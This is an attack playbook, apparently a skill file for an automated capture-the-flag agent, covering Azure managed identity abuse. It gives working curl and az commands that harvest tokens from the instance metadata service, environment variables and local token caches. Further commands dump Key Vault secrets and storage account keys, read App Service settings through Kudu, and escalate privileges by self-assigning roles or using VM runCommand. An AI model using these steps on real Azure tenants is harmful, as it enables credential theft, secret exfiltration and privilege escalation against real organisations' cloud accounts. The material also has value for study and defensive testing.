---
id: cloud/azure-attack
title: Azure Cloud Attack & Managed Identity Abuse
domain: cloud
tags: [azure, imds, managed-identity, arm, rbac, storage, keyvault, entra, graph, appservice, kudu, cloud]
triggers: [azure, imds, 169.254.169.254, managed identity, arm, subscription, tenant, storage, keyvault, entra, oauth]
summary: Harvest Azure managed identity tokens from IMDS/env, enumerate subscriptions/RBAC/storage/Key Vault, and escalate to capture flags.
---
# Azure Cloud Attack & Managed Identity Abuse

## 1. Harvest Credentials & Tokens
Check environment and files:
```bash
env | rg -i 'AZURE_|ARM_|CLIENT_ID|CLIENT_SECRET|TENANT|SUBSCRIPTION|IDENTITY'
ls -la ~/.azure/ /root/.azure/ /app/.azure/ 2>/dev/null
cat /proc/1/environ | tr '\0' '\n' | rg -i 'AZURE_|TOKEN|KEY'
```
**IMDS managed identity token** (requires header `Metadata: true`):
```bash
# instance metadata
curl -s -H Metadata:true 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
# token for ARM
curl -s -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
# token for Graph / Key Vault / Storage
curl -s -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net/'
```
- Parse `access_token` with `jq -r .access_token`; inspect JWT claims (`oid`, `tid`, `appid`, `roles`) by base64-decoding the payload.
- App Service / Functions env: `IDENTITY_ENDPOINT` + `IDENTITY_HEADER`:
```bash
curl -s "$IDENTITY_ENDPOINT?resource=https://management.azure.com/&api-version=2019-08-01" -H "X-IDENTITY-HEADER: $IDENTITY_HEADER"
```
- User-assigned identity: add `&client_id=<id>` or `&object_id=<id>`.
- Check `~/.azure/accessTokens.json`, `msal_token_cache.json`, service principal env (`AZURE_CLIENT_ID`, `AZURE_CLIENT_SECRET`, `AZURE_TENANT_ID`).

## 2. Enumerate with ARM REST (or `az` CLI if installed)
Use `TOKEN` from above:
```bash
curl -s -H "Authorization: Bearer $TOKEN" 'https://management.azure.com/subscriptions?api-version=2020-01-01' | jq '.value[].subscriptionId'
curl -s -H "Authorization: Bearer $TOKEN" 'https://management.azure.com/subscriptions/<sub>/resources?api-version=2021-04-01' | jq '.value[] | {name,type,location,id}'
curl -s -H "Authorization: Bearer $TOKEN" 'https://management.azure.com/subscriptions/<sub>/providers/Microsoft.Authorization/roleAssignments?api-version=2022-04-01' | jq '.value'
```
- If `az` CLI is installed (`which az`), `az login --identity` then `az account list`, `az resource list`, `az keyvault list`, `az storage account list`.
- Check role assignments at subscription/RG/resource scope; decode `roleDefinitionId` with `az role definition list --name <guid>` or ARM `/providers/Microsoft.Authorization/roleDefinitions/<guid>`.
- Look for `Owner`, `Contributor`, `User Access Administrator`, `Key Vault Secrets User`, `Storage Blob Data Contributor`.

## 3. High-Value Resources
- **Key Vault**: list vaults (`/providers/Microsoft.KeyVault/vaults`), get secret via data-plane:
```bash
KV_TOKEN=$(curl -s -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net/' | jq -r .access_token)
curl -s -H "Authorization: Bearer $KV_TOKEN" 'https://<vault>.vault.azure.net/secrets?api-version=7.4' | jq '.value[].id'
curl -s -H "Authorization: Bearer $KV_TOKEN" 'https://<vault>.vault.azure.net/secrets/<name>?api-version=7.4' | jq -r .value
```
- **Storage**: list accounts (`/providers/Microsoft.Storage/storageAccounts`), get keys:
```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN" 'https://management.azure.com/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Storage/storageAccounts/<acct>/listKeys?api-version=2023-01-01' | jq -r '.keys[0].value'
```
  Then use `az storage blob list --account-name <acct> --account-key <key> --container-name <c>` or REST with `x-ms-version`.
  Try anonymous/public containers first (`?restype=container&comp=list`).
- **VMs / VMSS**: `/providers/Microsoft.Compute/virtualMachines` -> `instanceView`, customData/userData, extensions (custom script often has secrets).
- **App Service / Functions**: list sites, `config/appsettings/list` (POST) to read env vars; Kudu (`https://<site>.scm.azurewebsites.net/api/settings` with publishing creds).
- **Automation / Runbooks / Logic Apps / AKS**: check for embedded creds and managed identity assignments.

## 4. Privilege Escalation & Flag Hunting
- With `Owner`/`User Access Administrator`: create role assignment for self (`Microsoft.Authorization/roleAssignments/write`), then read Key Vault/storage.
- With `Contributor`: read VM userData/extensions, App Service appsettings, storage keys; run commands via `runCommand` on VM (`/providers/Microsoft.Compute/virtualMachines/<vm>/runCommand`).
- Search all resources/configs for flags: appsettings, Key Vault secrets, storage blobs, VM userData, automation variables, tags, logs (Log Analytics).
- Check Azure DevOps / GitHub Actions secrets if repo access found.

## Pitfalls
- IMDS requires `Metadata: true` header; missing it returns 400.
- Tokens are audience-specific: ARM token won't work for Key Vault/Graph/Storage (request correct `resource=`).
- Subscription/RG IDs are GUIDs; extract from ARM responses, don't guess.
- Log identity object ID, subscription, and flag path in `facts.jsonl`.
